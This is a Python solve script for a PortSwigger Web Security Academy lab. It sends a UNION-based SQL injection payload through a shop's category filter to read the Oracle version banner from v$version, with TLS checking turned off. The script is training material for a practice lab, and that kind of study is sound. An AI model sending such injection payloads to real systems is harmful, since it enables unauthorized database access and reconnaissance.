#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection attack, querying the database type and version on Oracle.

Uses a UNION attack on the category filter to extract the Oracle version banner from v$version.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str) -> str:
    payload = "' UNION SELECT banner,NULL FROM v$version--"
    url = f"https://{lab_host}/filter"
    resp = requests.get(url, params={"category": payload}, verify=False)

    match = re.search(r'Oracle[^<\n]+', resp.text)
    return match.group(0).strip() if match else f"Version not found.\n{resp.text[:300]}"


def main():
    parser = argparse.ArgumentParser(
        description="UNION SQLi — extract Oracle version from v$version"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print(f"[*] Injecting UNION payload on {args.lab_host}")
    version = exploit(args.lab_host)
    print(f"[+] Oracle version: {version}")
    print("[*] Submit the version string to solve the lab.")


if __name__ == "__main__":
    main()
